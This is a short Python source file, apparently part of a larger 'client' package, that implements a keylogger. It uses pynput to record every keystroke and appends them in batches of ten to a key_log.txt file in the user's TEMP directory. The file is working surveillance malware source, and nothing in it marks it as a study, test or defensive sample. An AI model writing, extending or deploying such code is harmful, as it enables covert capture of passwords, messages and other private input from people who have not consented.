from client.imports import *

class Keylogger:
    def __init__(self):
        self.count = 0
        self.keys = []
        self.temp = os.environ.get("TEMP")

        with pynput.keyboard.Listener(on_press = self.on_press) as listener:
            listener.join()

    def on_press(self, e):
        self.keys.append(e)
        self.count += 1
        if self.count >= 10:
            self.count = 0
            self.write_file(self.keys)
            self.keys = []

    def write_file(self, keys):
        with open(f"{self.temp}/key_log.txt", "a+") as f:
            for key in keys:
                k = str(key).replace("'", "")
                if k.find("space") > 0:
                    f.write('  ')
                elif k.find("Key") == -1:
                    f.write(k)